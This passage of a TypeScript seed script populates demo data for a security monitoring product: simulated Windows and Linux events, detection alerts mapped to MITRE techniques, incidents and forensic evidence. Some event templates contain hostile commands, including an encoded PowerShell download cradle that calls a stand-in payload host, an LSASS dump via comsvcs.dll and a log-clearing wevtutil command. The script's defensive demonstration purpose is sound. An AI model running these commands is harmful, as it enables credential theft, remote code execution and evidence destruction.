      msg: 'An account failed to log on: Unknown user name or bad password (0xC000006D)', iocIdx: 2,
    },
    {
      code: 4688, action: 'process_created', category: 'process', severity: 'CRITICAL',
      provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', ep: 'ep_demo_win_fin04', agt: 'agt_demo_fin04',
      user: 'm.chen', domain: 'CORP',
      proc: { name: 'powershell.exe', path: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', command_line: 'powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwB1AHAAZABhAHQAZQAtAGMAZABuAC0AcwBlAGMAdQByAGkAdAB5AC4AaQBuAHYAYQBsAGkAZAAvAHMAdABhAGcAZQAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA', parent_name: 'winword.exe' },
      msg: 'Encoded PowerShell command spawned by Microsoft Word invoking remote stager URL', iocIdx: 9,
    },
    {
      code: 4672, action: 'special_privileges_assigned', category: 'privilege', severity: 'MEDIUM',
      provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', ep: 'ep_demo_win_sql01', agt: 'agt_demo_sql01',
      user: 'svc_backup', domain: 'CORP',
      msg: 'Special privileges assigned to new logon (SeDebugPrivilege, SeBackupPrivilege)',
    },
    {
      code: 7045, action: 'service_installed', category: 'system', severity: 'HIGH',
      provider: 'Service Control Manager', channel: 'System', ep: 'ep_demo_win_exec02', agt: 'agt_demo_exec02',
      user: 'SYSTEM', domain: 'NT AUTHORITY',
      proc: { name: 'svchost_updater.exe', path: 'C:\\ProgramData\\svchost_updater.exe', command_line: 'C:\\ProgramData\\svchost_updater.exe --daemon', parent_name: 'services.exe' },
      msg: 'A new service "WinTelemetryUpdater" was installed in the system pointing to ProgramData', iocIdx: 16,
    },
    {
      code: 1001, action: 'ssh_login_failed', category: 'authentication', severity: 'HIGH',
      provider: 'sshd', channel: '/var/log/auth.log', ep: 'ep_demo_lnx_web01', agt: 'agt_demo_web01',
      user: 'root', domain: 'local', net: { source_ip: '45.155.205.233', source_port: 55812, destination_ip: '10.0.10.12', destination_port: 22, protocol: 'TCP' },
      msg: 'Failed password for root from 45.155.205.233 port 55812 ssh2', iocIdx: 2,
    },
    {
      code: 3, action: 'network_connection', category: 'network', severity: 'CRITICAL',
      provider: 'Microsoft-Windows-Sysmon', channel: 'Microsoft-Windows-Sysmon/Operational', ep: 'ep_demo_win_exec02', agt: 'agt_demo_exec02',
      user: 'e.wright', domain: 'CORP',
      proc: { name: 'rundll32.exe', path: 'C:\\Windows\\System32\\rundll32.exe', command_line: 'rundll32.exe C:\\Temp\\update.dll,Start', parent_name: 'explorer.exe' },
      net: { source_ip: '10.0.2.18', source_port: 52310, destination_ip: '185.220.101.42', destination_port: 443, protocol: 'TCP' },
      msg: 'Outbound TLS beacon detected to known Cobalt Strike C2 IP 185.220.101.42:443', iocIdx: 0,
    },
    {
      code: 1102, action: 'audit_log_cleared', category: 'system', severity: 'HIGH',
      provider: 'Microsoft-Windows-Eventlog', channel: 'Security', ep: 'ep_demo_win_exec02', agt: 'agt_demo_exec02',
      user: 'e.wright', domain: 'CORP',
      msg: 'The audit log was cleared via wevtutil.exe cl Security',
    },
    {
      code: 4688, action: 'process_created', category: 'process', severity: 'CRITICAL',
      provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', ep: 'ep_demo_win_fin04', agt: 'agt_demo_fin04',
      user: 'm.chen', domain: 'CORP',
      proc: { name: 'rundll32.exe', path: 'C:\\Windows\\System32\\rundll32.exe', command_line: 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 684 C:\\Windows\\Temp\\lsass.dmp full', parent_name: 'cmd.exe' },
      msg: 'Potential LSASS memory dump attempt using comsvcs.dll MiniDump', iocIdx: 12,
    },
    {
      code: 4624, action: 'rdp_logon_success', category: 'authentication', severity: 'MEDIUM',
      provider: 'Microsoft-Windows-Security-Auditing', channel: 'Security', ep: 'ep_demo_win_sql01', agt: 'agt_demo_sql01',
      user: 'dba_admin', domain: 'CORP', net: { source_ip: '10.0.2.44', source_port: 50122, destination_ip: '10.0.1.25', destination_port: 3389, protocol: 'TCP' },
      msg: 'Remote Desktop (Logon Type 10) session established on WIN-SQL-PROD-01',
    },
    {
      code: 2001, action: 'http_request', category: 'network', severity: 'LOW',
      provider: 'nginx', channel: '/var/log/nginx/access.log', ep: 'ep_demo_lnx_web01', agt: 'agt_demo_web01',
      user: 'www-data', domain: 'local', net: { source_ip: '91.214.124.88', source_port: 49210, destination_ip: '10.0.10.12', destination_port: 443, protocol: 'TCP' },
      msg: 'GET /api/v1/auth/.env HTTP/1.1 403 Forbidden (Scanner probe)', iocIdx: 1,
    },
    {
      code: 11, action: 'file_created', category: 'file', severity: 'MEDIUM',
      provider: 'Microsoft-Windows-Sysmon', channel: 'Microsoft-Windows-Sysmon/Operational', ep: 'ep_demo_win_hr09', agt: 'agt_demo_hr09',
      user: 's.kapoor', domain: 'CORP',
      proc: { name: 'outlook.exe', path: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', command_line: 'OUTLOOK.EXE', parent_name: 'explorer.exe' },
      msg: 'Attachment saved to Downloads: invoice_q4_macro.xlsm', iocIdx: 17,
    },
    {
      code: 3001, action: 'sudo_command', category: 'privilege', severity: 'MEDIUM',
      provider: 'auditd', channel: '/var/log/audit/audit.log', ep: 'ep_demo_lnx_k8s03', agt: 'agt_demo_k8s03',
      user: 'ops_user', domain: 'local',
      proc: { name: 'sudo', path: '/usr/bin/sudo', command_line: 'sudo kubectl get secrets -A', parent_name: 'bash' },
      msg: 'Privileged command executed on Kubernetes staging node LNX-K8S-NODE-03',
    },
  ];

  const eventDocs: any[] = [];
  const totalDemoEvents = 180;
  for (let i = 0; i < totalDemoEvents; i++) {
    const tpl = eventTemplates[i % eventTemplates.length];
    const epDoc = endpoints[tpl.ep];
    const agtDoc = agents[tpl.agt];
    // Distribute evenly across last 24h, with extra density in recent 2 hours
    const offsetMins = i < 45 ? Math.floor((i / 45) * 120) + 1 : Math.floor(((i - 45) / (totalDemoEvents - 45)) * 1320) + 120;
    const ts = minutesAgo(offsetMins);
    const uuid = `evt-demo-${String(i + 1).padStart(4, '0')}`;
    const iocDoc = tpl.iocIdx !== undefined ? iocs[tpl.iocIdx] : undefined;
    const tiMatches = iocDoc
      ? [
          {
            indicatorId: iocDoc._id.toString(),
            type: iocDoc.type,
            value: iocDoc.value,
            classification: iocDoc.classification,
            severity: iocDoc.severity,
            confidence: iocDoc.confidence,
            source: iocDoc.source,
            tags: iocDoc.tags,
            matchedAt: ts,
          },
        ]
      : [];

    const doc = await SecurityEvent.findOneAndUpdate(
      { event_uuid: uuid },
      {
        $set: {
          schema_version: '1.0.0',
          agent_id: agtDoc._id,
          endpoint_id: epDoc._id,
          source_record_id: 900000 + i,
          '@timestamp': ts,
          ingested_at: new Date(ts.getTime() + 1500),
          event: {
            code: tpl.code,
            action: tpl.action,
            category: tpl.category,
            severity: tpl.severity,
            provider: tpl.provider,
            channel: tpl.channel,
          },
          host: {
            hostname: epDoc.hostname,
            ip: epDoc.network_interfaces[0]?.ipv4[0] || '10.0.0.1',
            os: epDoc.os_family === 'linux' ? 'linux' : 'windows',
            os_version: epDoc.os_details.platform,
          },
          user: { name: tpl.user, domain: tpl.domain },
          process: tpl.proc ? { ...tpl.proc, pid: 1200 + (i * 17) % 8000, parent_pid: 600 + (i * 7) % 1000 } : undefined,
          network: tpl.net,
          message: tpl.msg,
          threat_intel_matches: tiMatches,
          source_data: { demo: true, sequence: i + 1 },
          raw: { event_id: tpl.code, channel: tpl.channel, computer: epDoc.hostname, demo: true },
          metadata: {
            batch_id: `batch_demo_${Math.floor(i / 10) + 1}`,
            agent_version: agtDoc.version,
            normalized_by: 'sentinelx-ingestion-v1.0.0',
            schema_error: false,
          },
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    eventDocs.push({ doc, iocDoc, epDoc });
  }

  // ---------------------------------------------------------------------------
  // 8. ALERTS (18 alerts spanning all severities & statuses)
  // ---------------------------------------------------------------------------
  const alertSpecs: Array<{
    alert_id: string;
    rule_id: string;
    title: string;
    severity: AlertSeverity;
    confidence: number;
    status: AlertStatus;
    ep: string;
    agt: string;
    user: string;
    srcIp?: string;
    proc?: string;
    details: string;
    tactic: string;
    techId: string;
    techName: string;
    minsAgo: number;
    iocIdx?: number;
  }> = [
    { alert_id: 'ALT-DEMO-1001', rule_id: 'NET-C2-BEACON-012', title: 'Outbound C2 Beaconing to Cobalt Strike Node', severity: 'CRITICAL', confidence: 97, status: 'ESCALATED', ep: 'ep_demo_win_exec02', agt: 'agt_demo_exec02', user: 'e.wright', srcIp: '185.220.101.42', proc: 'rundll32.exe', details: 'Repeated encrypted beacons to 185.220.101.42:443 matched active C2 feed.', tactic: 'Command and Control', techId: 'T1071.001', techName: 'Web Protocols', minsAgo: 6, iocIdx: 0 },
    { alert_id: 'ALT-DEMO-1002', rule_id: 'WIN-LSASS-DUMP-009', title: 'LSASS Memory Dump Attempt via comsvcs.dll', severity: 'CRITICAL', confidence: 95, status: 'UNDER_INVESTIGATION', ep: 'ep_demo_win_fin04', agt: 'agt_demo_fin04', user: 'm.chen', srcIp: '10.0.2.44', proc: 'rundll32.exe', details: 'MiniDump command executed against LSASS PID 684 outputting to Temp.', tactic: 'Credential Access', techId: 'T1003.001', techName: 'LSASS Memory', minsAgo: 18, iocIdx: 12 },
    { alert_id: 'ALT-DEMO-1003', rule_id: 'WIN-LOGON-BURST-SUCCESS-004', title: 'Brute Force Followed by Successful AD Logon', severity: 'CRITICAL', confidence: 93, status: 'CONFIRMED_TRUE_POSITIVE', ep: 'ep_demo_win_dc01', agt: 'agt_demo_dc01', user: 'svc_finance', srcIp: '45.155.205.233', details: '14 failed logon attempts followed by a successful Kerberos logon within 90s.', tactic: 'Credential Access', techId: 'T1110', techName: 'Brute Force', minsAgo: 29, iocIdx: 2 },
    { alert_id: 'ALT-DEMO-1004', rule_id: 'WIN-POWERSHELL-ENCODED-002', title: 'Obfuscated PowerShell Download Cradle from Word', severity: 'HIGH', confidence: 91, status: 'UNDER_INVESTIGATION', ep: 'ep_demo_win_fin04', agt: 'agt_demo_fin04', user: 'm.chen', proc: 'powershell.exe', details: 'Hidden base64-encoded PowerShell downloading stage payload from update-cdn-security.invalid.', tactic: 'Execution', techId: 'T1059.001', techName: 'PowerShell', minsAgo: 34, iocIdx: 9 },
    { alert_id: 'ALT-DEMO-1005', rule_id: 'LNX-SSH-BRUTE-008', title: 'High-Volume SSH Brute Force Against DMZ Web Server', severity: 'HIGH', confidence: 88, status: 'NEW', ep: 'ep_demo_lnx_web01', agt: 'agt_demo_web01', user: 'root', srcIp: '45.155.205.233', details: '38 failed SSH password attempts from external scanner 45.155.205.233.', tactic: 'Credential Access', techId: 'T1110.001', techName: 'Password Guessing', minsAgo: 9, iocIdx: 2 },
    { alert_id: 'ALT-DEMO-1006', rule_id: 'WIN-SECURITY-LOG-CLEARED-006', title: 'Windows Security Event Log Cleared via wevtutil', severity: 'HIGH', confidence: 96, status: 'ESCALATED', ep: 'ep_demo_win_exec02', agt: 'agt_demo_exec02', user: 'e.wright', proc: 'wevtutil.exe', details: 'Event ID 1102 triggered immediately prior to endpoint isolation.', tactic: 'Defense Evasion', techId: 'T1070.001', techName: 'Clear Windows Event Logs', minsAgo: 44 },
    { alert_id: 'ALT-DEMO-1007', rule_id: 'WIN-BRUTE-FORCE-001', title: 'Repeated Failed Logons for Administrator Account', severity: 'HIGH', confidence: 85, status: 'ACKNOWLEDGED', ep: 'ep_demo_win_dc01', agt: 'agt_demo_dc01', user: 'Administrator', srcIp: '91.214.124.88', details: '11 consecutive 4625 failures detected targeting Domain Controller.', tactic: 'Credential Access', techId: 'T1110.003', techName: 'Password Spraying', minsAgo: 62, iocIdx: 1 },
    { alert_id: 'ALT-DEMO-1008', rule_id: 'WIN-SERVICE-CREATED-003', title: 'Suspicious Persistence Service Installed in ProgramData', severity: 'HIGH', confidence: 89, status: 'CONFIRMED_TRUE_POSITIVE', ep: 'ep_demo_win_exec02', agt: 'agt_demo_exec02', user: 'SYSTEM', proc: 'svchost_updater.exe', details: 'Service "WinTelemetryUpdater" created referencing masqueraded binary.', tactic: 'Persistence', techId: 'T1543.003', techName: 'Windows Service', minsAgo: 78, iocIdx: 16 },
    { alert_id: 'ALT-DEMO-1009', rule_id: 'WIN-RDP-SUSPICIOUS-005', title: 'Unusual After-Hours RDP Session to Production SQL', severity: 'MEDIUM', confidence: 79, status: 'NEW', ep: 'ep_demo_win_sql01', agt: 'agt_demo_sql01', user: 'dba_admin', srcIp: '10.0.2.44', details: 'Logon Type 10 RDP session initiated from finance workstation WIN-FIN-WKSTN-04.', tactic: 'Lateral Movement', techId: 'T1021.001', techName: 'Remote Desktop Protocol', minsAgo: 52 },
    { alert_id: 'ALT-DEMO-1010', rule_id: 'WIN-PRIVILEGE-USE-007', title: 'SeDebugPrivilege Assigned to Service Account', severity: 'MEDIUM', confidence: 74, status: 'ACKNOWLEDGED', ep: 'ep_demo_win_sql01', agt: 'agt_demo_sql01', user: 'svc_backup', details: 'Backup account received elevated debugging rights outside maintenance window.', tactic: 'Privilege Escalation', techId: 'T1068', techName: 'Exploitation for Privilege Escalation', minsAgo: 110 },
    { alert_id: 'ALT-DEMO-1011', rule_id: 'WIN-SCHED-TASK-011', title: 'New Scheduled Task Created in User AppData', severity: 'MEDIUM', confidence: 81, status: 'UNDER_INVESTIGATION', ep: 'ep_demo_win_hr09', agt: 'agt_demo_hr09', user: 's.kapoor', proc: 'schtasks.exe', details: 'Scheduled task "EdgeSyncHelper" triggers every 15 minutes.', tactic: 'Persistence', techId: 'T1053.005', techName: 'Scheduled Task', minsAgo: 135 },
    { alert_id: 'ALT-DEMO-1012', rule_id: 'LNX-SUDO-PRIV-010', title: 'Elevated Secret Enumeration on Kubernetes Node', severity: 'MEDIUM', confidence: 70, status: 'RESOLVED', ep: 'ep_demo_lnx_k8s03', agt: 'agt_demo_k8s03', user: 'ops_user', proc: 'sudo', details: 'Verified as planned staging rotation by platform team.', tactic: 'Discovery', techId: 'T1613', techName: 'Container and Resource Discovery', minsAgo: 215 },
    { alert_id: 'ALT-DEMO-1013', rule_id: 'WIN-RDP-SUSPICIOUS-005', title: 'Phishing Attachment Saved on HR Workstation', severity: 'HIGH', confidence: 87, status: 'NEW', ep: 'ep_demo_win_hr09', agt: 'agt_demo_hr09', user: 's.kapoor', proc: 'outlook.exe', details: 'Known phishing macro document invoice_q4_macro.xlsm written to disk.', tactic: 'Initial Access', techId: 'T1566.001', techName: 'Spearphishing Attachment', minsAgo: 112, iocIdx: 17 },
    { alert_id: 'ALT-DEMO-1014', rule_id: 'NET-C2-BEACON-012', title: 'DNS Lookup for Flagged C2 Domain', severity: 'CRITICAL', confidence: 94, status: 'RESOLVED', ep: 'ep_demo_win_fin04', agt: 'agt_demo_fin04', user: 'm.chen', srcIp: '10.0.2.44', details: 'DNS query to update-cdn-security.invalid blocked at egress sinkhole.', tactic: 'Command and Control', techId: 'T1071.004', techName: 'DNS', minsAgo: 310, iocIdx: 5 },
    { alert_id: 'ALT-DEMO-1015', rule_id: 'WIN-SERVICE-CREATED-003', title: 'Authorized Endpoint Agent Auto-Upgrade Service', severity: 'LOW', confidence: 40, status: 'CLOSED_FALSE_POSITIVE', ep: 'ep_demo_win_dc01', agt: 'agt_demo_dc01', user: 'SYSTEM', details: 'Confirmed benign SentinelX agent updater service registration.', tactic: 'Persistence', techId: 'T1543.003', techName: 'Windows Service', minsAgo: 480 },
    { alert_id: 'ALT-DEMO-1016', rule_id: 'LNX-SSH-BRUTE-008', title: 'External Vulnerability Scanner Probing DMZ Nginx', severity: 'LOW', confidence: 65, status: 'CLOSED_FALSE_POSITIVE', ep: 'ep_demo_lnx_web01', agt: 'agt_demo_web01', user: 'www-data', srcIp: '203.0.113.19', details: 'Approved quarterly external penetration test probe.', tactic: 'Reconnaissance', techId: 'T1595.001', techName: 'Active Scanning', minsAgo: 620 },
    { alert_id: 'ALT-DEMO-1017', rule_id: 'WIN-PRIVILEGE-USE-007', title: 'Domain Admin Session Opened During Change Window', severity: 'INFORMATIONAL', confidence: 35, status: 'RESOLVED', ep: 'ep_demo_win_dc01', agt: 'agt_demo_dc01', user: 'admin', details: 'Correlated with approved Change Ticket CHG-4412.', tactic: 'Privilege Escalation', techId: 'T1078', techName: 'Valid Accounts', minsAgo: 890 },
    { alert_id: 'ALT-DEMO-1018', rule_id: 'WIN-BRUTE-FORCE-001', title: 'Service Account Lockout After Password Rotation', severity: 'MEDIUM', confidence: 58, status: 'RESOLVED', ep: 'ep_demo_win_sql01', agt: 'agt_demo_sql01', user: 'svc_etl', details: 'Stale credential cache caused 6 rapid authentication failures.', tactic: 'Credential Access', techId: 'T1110', techName: 'Brute Force', minsAgo: 1200 },
  ];

  const alertMap: Record<string, any> = {};
  for (let i = 0; i < alertSpecs.length; i++) {
    const a = alertSpecs[i];
    const epDoc = endpoints[a.ep];
    const ts = minutesAgo(a.minsAgo);
    const iocDoc = a.iocIdx !== undefined ? iocs[a.iocIdx] : undefined;
    const doc = await Alert.findOneAndUpdate(
      { alert_id: a.alert_id },
      {
        $set: {
          rule_id: a.rule_id,
          title: a.title,
          severity: a.severity,
          confidence: a.confidence,
          status: a.status,
          agent_id: a.agt,
          endpoint_id: epDoc.endpoint_id,
          endpoint_details: { hostname: epDoc.hostname, ip: epDoc.network_interfaces[0]?.ipv4[0], os: epDoc.os_family, criticality: epDoc.criticality },
          trigger_event_ids: [`evt-demo-${String((i % 50) + 1).padStart(4, '0')}`],
          trigger_summary: {
            user_name: a.user,
            hostname: epDoc.hostname,
            source_ip: a.srcIp,
            process_name: a.proc,
            details: a.details,
          },
          evidence: [
            {
              event_uuid: `evt-demo-${String((i % 50) + 1).padStart(4, '0')}`,
              timestamp: ts.toISOString(),
              event_code: 4688,
              action: 'detection_match',
              description: a.details,
              data: { rule_id: a.rule_id, hostname: epDoc.hostname, confidence: a.confidence },
            },
          ],
          mitre_mappings: [{ tactic: a.tactic, technique_id: a.techId, technique_name: a.techName }],
          threat_intel_matches: iocDoc
            ? [{ indicatorId: iocDoc._id.toString(), type: iocDoc.type, value: iocDoc.value, classification: iocDoc.classification, severity: iocDoc.severity, confidence: iocDoc.confidence, source: iocDoc.source, tags: iocDoc.tags, matchedAt: ts }]
            : [],
          assigned_to: pickAnalystId(i),
          triage_history: [
            { author: 'DETECTION_ENGINE', action: 'ALERT_CREATED', notes: `Triggered by ${a.rule_id}`, timestamp: ts },
            ...(a.status !== 'NEW'
              ? [{ author: pickAnalyst(i), action: `STATUS_${a.status}`, notes: 'Initial analyst triage completed during live investigation.', timestamp: new Date(ts.getTime() + 4 * 60 * 1000) }]
              : []),
          ],
          suppression_fingerprint: sha256(`demo-fp-${a.alert_id}`),
          created_at: ts,
          updated_at: new Date(ts.getTime() + 5 * 60 * 1000),
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    alertMap[a.alert_id] = doc;
  }

  // ---------------------------------------------------------------------------
  // 9. THREAT INTEL MATCH LOGS (20 recent enrichment hits)
  // ---------------------------------------------------------------------------
  await ThreatIntelMatchLog.deleteMany({ target_id: { $regex: /^(evt-demo-|ALT-DEMO-)/ } });
  const matchLogEntries = eventDocs
    .filter((e) => e.iocDoc)
    .slice(0, 14)
    .map((e) => ({
      indicator_id: e.iocDoc._id,
      indicator_value: e.iocDoc.value,
      indicator_type: e.iocDoc.type,
      classification: e.iocDoc.classification,
      severity: e.iocDoc.severity,
      confidence: e.iocDoc.confidence,
      target_type: 'event' as const,
      target_id: e.doc.event_uuid,
      matched_observable: e.iocDoc.value,
      source: e.iocDoc.source,
      tags: e.iocDoc.tags,
      endpoint_hostname: e.epDoc.hostname,
      matched_at: e.doc['@timestamp'],
    }));
  for (const a of alertSpecs.filter((x) => x.iocIdx !== undefined).slice(0, 6)) {
    const ioc = iocs[a.iocIdx!];
    matchLogEntries.push({
      indicator_id: ioc._id,
      indicator_value: ioc.value,
      indicator_type: ioc.type,
      classification: ioc.classification,
      severity: ioc.severity,
      confidence: ioc.confidence,
      target_type: 'event' as const, // schema allows 'event' | 'alert'
      target_id: a.alert_id,
      matched_observable: ioc.value,
      source: ioc.source,
      tags: ioc.tags,
      endpoint_hostname: endpoints[a.ep].hostname,
      matched_at: minutesAgo(a.minsAgo),
    });
  }
  await ThreatIntelMatchLog.insertMany(matchLogEntries.map((m) => (m.target_id.startsWith('ALT-') ? { ...m, target_type: 'alert' } : m)));

  // ---------------------------------------------------------------------------
  // 10. INCIDENTS (6 full case-management incidents)
  // ---------------------------------------------------------------------------
  const incidentSpecs: Array<{
    incident_id: string;
    title: string;
    description: string;
    severity: IncidentSeverity;
    priority: IncidentPriority;
    status: IncidentStatus;
    classification: 'TRUE_POSITIVE' | 'FALSE_POSITIVE' | 'BENIGN_SUSPICIOUS' | 'UNCLASSIFIED' | 'SECURITY_INCIDENT';
    alerts: string[];
    eps: string[];
    users: string[];
    mitre: Array<{ tactic: string; technique_id: string; technique_name: string }>;
    containment?: string;
    closure_reason?: string;
    minsAgo: number;
  }> = [
    {
      incident_id: 'INC-2026-001',
      title: 'Executive Endpoint C2 Beaconing & Log Clearing',
      description: 'Endpoint WIN-EXEC-LAPTOP-02 exhibited encrypted C2 beacons to 185.220.101.42, installed persistence service WinTelemetryUpdater, and cleared Windows Security logs via wevtutil.',
      severity: 'CRITICAL', priority: 'P1', status: 'CONTAINED', classification: 'TRUE_POSITIVE',
      alerts: ['ALT-DEMO-1001', 'ALT-DEMO-1006', 'ALT-DEMO-1008'],
      eps: ['ep_demo_win_exec02'], users: ['e.wright'],
      mitre: [
        { tactic: 'Command and Control', technique_id: 'T1071.001', technique_name: 'Web Protocols' },
        { tactic: 'Defense Evasion', technique_id: 'T1070.001', technique_name: 'Clear Windows Event Logs' },
        { tactic: 'Persistence', technique_id: 'T1543.003', technique_name: 'Windows Service' },
      ],
      containment: 'Host isolated via SentinelX Response Playbook; agent credentials queued for rotation; outbound traffic to 185.220.101.42 blocked at perimeter firewall.',
      minsAgo: 45,
    },
    {
      incident_id: 'INC-2026-002',
      title: 'Finance Workstation PowerShell Cradle & LSASS Dump',
      description: 'Malicious macro spawned obfuscated PowerShell on WIN-FIN-WKSTN-04 followed by comsvcs.dll MiniDump attempt against lsass.exe memory.',
      severity: 'CRITICAL', priority: 'P1', status: 'INVESTIGATING', classification: 'SECURITY_INCIDENT',
      alerts: ['ALT-DEMO-1002', 'ALT-DEMO-1004', 'ALT-DEMO-1014'],
      eps: ['ep_demo_win_fin04', 'ep_demo_win_sql01'], users: ['m.chen', 'dba_admin'],
      mitre: [
        { tactic: 'Execution', technique_id: 'T1059.001', technique_name: 'PowerShell' },
        { tactic: 'Credential Access', technique_id: 'T1003.001', technique_name: 'LSASS Memory' },
      ],
      minsAgo: 90,
    },
    {
      incident_id: 'INC-2026-003',
      title: 'Active Directory Credential Brute Force & Compromise',
      description: 'External IP 45.155.205.233 executed distributed password guessing against WIN-DC-01 culminating in a successful logon on svc_finance.',
      severity: 'HIGH', priority: 'P2', status: 'OPEN', classification: 'TRUE_POSITIVE',
      alerts: ['ALT-DEMO-1003', 'ALT-DEMO-1007'],
      eps: ['ep_demo_win_dc01'], users: ['svc_finance', 'Administrator'],
      mitre: [{ tactic: 'Credential Access', technique_id: 'T1110', technique_name: 'Brute Force' }],
      minsAgo: 150,
    },
    {
      incident_id: 'INC-2026-004',
      title: 'DMZ Edge Web Server SSH Brute Force Wave',
      description: 'Sustained automated SSH login brute force detected on LNX-WEB-DMZ-01 from known scanner infrastructure.',
      severity: 'HIGH', priority: 'P2', status: 'NEW', classification: 'UNCLASSIFIED',
      alerts: ['ALT-DEMO-1005'],
      eps: ['ep_demo_lnx_web01'], users: ['root'],
      mitre: [{ tactic: 'Credential Access', technique_id: 'T1110.001', technique_name: 'Password Guessing' }],
      minsAgo: 25,
    },
    {
      incident_id: 'INC-2026-005',
      title: 'HR Spearphishing Macro & Scheduled Task Review',
      description: 'User s.kapoor downloaded invoice_q4_macro.xlsm from Outlook followed by a suspicious scheduled task registration.',
      severity: 'MEDIUM', priority: 'P3', status: 'INVESTIGATING', classification: 'BENIGN_SUSPICIOUS',
      alerts: ['ALT-DEMO-1011', 'ALT-DEMO-1013'],
      eps: ['ep_demo_win_hr09'], users: ['s.kapoor'],
      mitre: [
        { tactic: 'Initial Access', technique_id: 'T1566.001', technique_name: 'Spearphishing Attachment' },
        { tactic: 'Persistence', technique_id: 'T1053.005', technique_name: 'Scheduled Task' },
      ],
      minsAgo: 220,
    },
    {
      incident_id: 'INC-2026-006',
      title: 'Staging Kubernetes Secret Enumeration (Resolved)',
      description: 'Elevated kubectl secret inspection by ops_user confirmed as authorized credential rotation rehearsal.',
      severity: 'LOW', priority: 'P4', status: 'RESOLVED', classification: 'FALSE_POSITIVE',
      alerts: ['ALT-DEMO-1012'],
      eps: ['ep_demo_lnx_k8s03'], users: ['ops_user'],
      mitre: [{ tactic: 'Discovery', technique_id: 'T1613', technique_name: 'Container and Resource Discovery' }],
      closure_reason: 'Authorized maintenance activity verified with Platform Engineering ticket ENG-882.',
      minsAgo: 540,
    },
  ];

  const incidentMap: Record<string, any> = {};
  for (let i = 0; i < incidentSpecs.length; i++) {
    const inc = incidentSpecs[i];
    const ts = minutesAgo(inc.minsAgo);
    const affected = inc.eps.map((eid) => {
      const ep = endpoints[eid];
      return { endpoint_id: ep._id, hostname: ep.hostname, ip: ep.network_interfaces[0]?.ipv4[0], os: ep.os_family };
    });
    const doc = await Incident.findOneAndUpdate(
      { incident_id: inc.incident_id },
      {
        $set: {
          title: inc.title,
          description: inc.description,
          severity: inc.severity,
          priority: inc.priority,
          status: inc.status,
          classification: inc.classification,
          assigned_to: pickAnalystId(i),
          assigned_by: adminId,
          assigned_at: new Date(ts.getTime() + 3 * 60 * 1000),
          created_by: adminId,
          alert_ids: inc.alerts,
          affected_endpoints: affected,
          affected_users: inc.users,
          mitre_techniques: inc.mitre,
          containment_notes: inc.containment,
          closure_reason: inc.closure_reason,
          resolved_at: inc.status === 'RESOLVED' || inc.status === 'CLOSED' ? minutesAgo(inc.minsAgo - 40) : null,
          timeline: [
            { timestamp: ts, type: 'CREATED', author: adminName, title: 'Incident Opened', description: `Case ${inc.incident_id} created from ${inc.alerts.length} correlated alert(s).` },
            { timestamp: new Date(ts.getTime() + 5 * 60 * 1000), type: 'ASSIGNMENT', author: adminName, title: 'Lead Analyst Assigned', description: `Assigned to ${pickAnalyst(i)} for investigation.` },
            ...(inc.containment
              ? [{ timestamp: new Date(ts.getTime() + 18 * 60 * 1000), type: 'CONTAINMENT', author: pickAnalyst(i), title: 'Endpoint Isolated', description: inc.containment }]
              : []),
          ],
          comments: [
            { author: pickAnalyst(i), user_id: pickAnalystId(i), content: 'Correlated endpoint telemetry and IOC enrichments attached. Monitoring lateral movement paths.', created_at: new Date(ts.getTime() + 12 * 60 * 1000) },
          ],
          created_at: ts,
          updated_at: new Date(ts.getTime() + 20 * 60 * 1000),
        },
      },
      { upsert: true, new: true, setDefaultsOnInsert: true }
    );
    incidentMap[inc.incident_id] = doc;
    for (const aid of inc.alerts) {
      await Alert.updateOne({ alert_id: aid }, { $set: { incident_id: doc._id } });
    }
  }

  // ---------------------------------------------------------------------------
  // 11. INVESTIGATION EVIDENCE & FINDINGS (6 each)
  // ---------------------------------------------------------------------------
  const evidenceSpecs = [
    { evidence_id: 'EVD-DEMO-001', inc: 'INC-2026-001', title: 'EXEC-02 Memory Dump (rundll32 region)', type: 'memory_dump' as const, file: 'exec02_rundll32_mem.dmp', size: 184520192, ep: 'ep_demo_win_exec02', status: 'verified' as const },
    { evidence_id: 'EVD-DEMO-002', inc: 'INC-2026-001', title: 'C2 TLS Beaconing Packet Capture', type: 'pcap' as const, file: 'exec02_c2_beacon_185_220.pcapng', size: 24117248, ep: 'ep_demo_win_exec02', status: 'verified' as const },
    { evidence_id: 'EVD-DEMO-003', inc: 'INC-2026-002', title: 'Decoded PowerShell Script Block 4104', type: 'log_snippet' as const, file: 'fin04_ps_scriptblock_4104.txt', size: 14820, ep: 'ep_demo_win_fin04', status: 'verified' as const },
    { evidence_id: 'EVD-DEMO-004', inc: 'INC-2026-002', title: 'LSASS Minidump Artifact (quarantined)', type: 'process_dump' as const, file: 'lsass.dmp.quarantine', size: 73400320, ep: 'ep_demo_win_fin04', status: 'unverified' as const },
    { evidence_id: 'EVD-DEMO-005', inc: 'INC-2026-003', title: 'AD Kerberos Auth Window Export', type: 'log_snippet' as const, file: 'dc01_kerberos_4625_burst.json', size: 421900, ep: 'ep_demo_win_dc01', status: 'verified' as const },
    { evidence_id: 'EVD-DEMO-006', inc: 'INC-2026-005', title: 'Phishing Attachment Sample (xlsm)', type: 'file' as const, file: 'invoice_q4_macro.xlsm.bin', size: 96256, ep: 'ep_demo_win_hr09', status: 'mismatch' as const },
  ];
  for (const e of evidenceSpecs) {
    const hash = sha256(e.evidence_id + e.file);
    await InvestigationEvidence.findOneAndUpdate(
      { evidence_id: e.evidence_id },
      {
        $set: {
          incident_id: incidentMap[e.inc]._id,
          title: e.title,
          description: `Collected forensic artifact from ${endpoints[e.ep].hostname} for ${e.inc}.`,
          evidence_type: e.type,
          source_endpoint_id: e.ep,
          collected_at: minutesAgo(35),
          collected_by: adminName,
          file_name: e.file,
          file_size: e.size,
